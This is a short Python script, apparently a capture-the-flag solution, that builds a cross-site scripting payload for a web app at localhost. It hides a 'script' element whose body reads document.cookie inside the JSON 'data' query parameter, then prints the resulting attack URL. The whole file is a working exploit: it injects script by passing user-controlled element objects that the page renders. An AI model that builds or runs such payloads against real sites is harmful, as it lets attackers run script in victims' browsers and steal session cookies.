#!/usr/bin/env python3

import json
from urllib.parse import urlencode

HOST = "http://localhost:8000"
# HOST = "http://web"

script = "console.log(document.cookie)"
data = {
    "title": "XSS",
    "rows": [
        {
            "rank": {"type": "script", "props": {"children": script}},
            "items": [],
        }
    ],
}
query = urlencode({"data": json.dumps(data)})
print(f"{HOST}/?{query}")
